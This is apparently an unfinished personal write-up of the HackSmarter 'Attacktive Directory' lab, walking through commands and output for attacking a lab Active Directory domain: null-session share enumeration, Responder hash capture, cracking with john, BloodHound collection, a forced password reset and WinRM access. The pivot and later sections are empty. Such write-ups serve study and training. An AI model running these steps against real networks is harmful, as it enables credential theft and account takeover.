# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/7ee340aa-68ab-47da-b529-1590a71df378/take/32---enumeration
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=hack.smarter
IP=10.1.237.141
USER=
PASS=

## Enumeration 

#### Found writable share 

```
nxc smb $IP -u '' -p '' --shares                                                      
SMB         10.1.237.141    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hack.smarter) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.237.141    445    DC01             [+] hack.smarter\: 
SMB         10.1.237.141    445    DC01             [*] Enumerated shares
SMB         10.1.237.141    445    DC01             Share           Permissions     Remark
SMB         10.1.237.141    445    DC01             -----           -----------     ------
SMB         10.1.237.141    445    DC01             ADMIN$                          Remote Admin
SMB         10.1.237.141    445    DC01             C$                              Default share
SMB         10.1.237.141    445    DC01             IPC$                            Remote IPC
SMB         10.1.237.141    445    DC01             NETLOGON                        Logon server share 
SMB         10.1.237.141    445    DC01             Share           READ,WRITE      
SMB         10.1.237.141    445    DC01             SYSVOL                          Logon server share 

```

#### Responder Poison, put malicious link and listening

```
bob.ross::HACK:6bbb4b7dd671264e:AFB47F1C99C04F99F1D6EC38FC425CC4:010100000000000000B51B5CD997DD0120A95827230C361700000000020008004D004B004F004A0001001E00570049004E002D0032005900530034004100520045003000440038004F0004003400570049004E002D0032005900530034004100520045003000440038004F002E004D004B004F004A002E004C004F00430041004C00030014004D004B004F004A002E004C004F00430041004C00050014004D004B004F004A002E004C004F00430041004C000700080000B51B5CD997DD010600040002000000080030003000000000000000010000000020000080995B5BFCA5A8A7DF6DE9C630F44682E4E0EA5C1C77C6EC26C333677BCCDA790A001000000000000000000000000000000000000900260063006900660073002F00310030002E003200300030002E003100340038002E003200310030000000000000000000
```

#### Crack!!!

```
john hash_ntlm --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
137Password123!@# (bob.ross)     
1g 0:00:00:03 DONE (2026-12-29 21:16) 0.2597g/s 3447Kp/s 3447Kc/s 3447KC/s 14822156..13761619040
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 

```

DOMAIN=hack.smarter
IP=10.1.237.141
USER=bob.ross
PASS='137Password123!@#'

#### BloodHound

```
nxc ldap $IP -u $USER -p $PASS -d $DOMAIN --bloodhound --collection all --dns-server $IP
LDAP        10.1.237.141    389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hack.smarter) (signing:None) (channel binding:No TLS cert) 
LDAP        10.1.237.141    389    DC01             [+] hack.smarter\bob.ross:137Password123!@# 
LDAP        10.1.237.141    389    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
LDAP        10.1.237.141    389    DC01             Resolved collection methods: container, trusts, rdp, psremote, objectprops, localadmin, dcom, acl, session, group
LDAP        10.1.237.141    389    DC01             Done in 1M 5S
LDAP        10.1.237.141    389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.1.237.141_2026-12-29_212037_bloodhound.zip
```

#### General All
![](assets/Pasted%20image%2020261229212803.png)

#### Force Change Alice.wonderland's Password

```
nxc smb "$IP" -u "$USER" -p "$PASS" -M change-password -o USER="$TUSER" NEWPASS=NewPass123!
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.1.237.141    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hack.smarter) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.237.141    445    DC01             [+] hack.smarter\bob.ross:137Password123!@# 
SMB         10.1.237.141    445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
CHANGE-P... 10.1.237.141    445    DC01             [+] Successfully changed password for Alice.wonderland

```

DOMAIN=hack.smarter
IP=10.1.237.141
USER=Alice.wonderland
PASS='NewPass123!'

#### Get the remote privilege

![](assets/Pasted%20image%2020261229213158.png)

## Initial Access 

## Post Exploitation 

#### Found Pivot Listening Port 1433 MSSQL

```
vil-WinRM* PS C:\Users\alice.wonderland\desktop> netstat -ano | findstr LISTENING
  TCP    0.0.0.0:88             0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       916
  TCP    0.0.0.0:389            0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:464            0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:593            0.0.0.0:0              LISTENING       916
  TCP    0.0.0.0:636            0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:3268           0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:3269           0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       396
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:9389           0.0.0.0:0              LISTENING       3380
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       564
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1220
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:49671          0.0.0.0:0              LISTENING       1692
  TCP    0.0.0.0:49672          0.0.0.0:0              LISTENING       2572
  TCP    0.0.0.0:49675          0.0.0.0:0              LISTENING       1916
  TCP    0.0.0.0:49676          0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:49679          0.0.0.0:0              LISTENING       2916
  TCP    0.0.0.0:49703          0.0.0.0:0              LISTENING       652
  TCP    0.0.0.0:49721          0.0.0.0:0              LISTENING       2036
  TCP    0.0.0.0:49830          0.0.0.0:0              LISTENING       3424
  TCP    10.1.237.141:53        0.0.0.0:0              LISTENING       2036
  TCP    10.1.237.141:139       0.0.0.0:0              LISTENING       4
  TCP    127.0.0.1:53           0.0.0.0:0              LISTENING       2036
  TCP    ==127.0.0.1:1433==         0.0.0.0:0              LISTENING       4228


```


#### Test-NetConnection: only 127.0.0.1 can access the port
```
*Evil-WinRM* PS C:\Users\alice.wonderland\Documents> Test-NetConnection 10.1.237.141 -Port 1433
 
Warning: TCP connect to (10.1.237.141 : 1433) failed


ComputerName           : 10.1.237.141
RemoteAddress          : 10.1.237.141
RemotePort             : 1433
InterfaceAlias         :
SourceAddress          :
PingSucceeded          : True
PingReplyDetails (RTT) : 0 ms
TcpTestSucceeded       : False



*Evil-WinRM* PS C:\Users\alice.wonderland\Documents> Test-NetConnection 127.0.0.1 -Port 1433


ComputerName     : 127.0.0.1
RemoteAddress    : 127.0.0.1
RemotePort       : 1433
InterfaceAlias   :
SourceAddress    :
TcpTestSucceeded : True

```

### Pivot the port with Chaesel

#### 

```

```
## Privilege Escalation 

## Flags  

**Try youself**
## Takeaway 


## References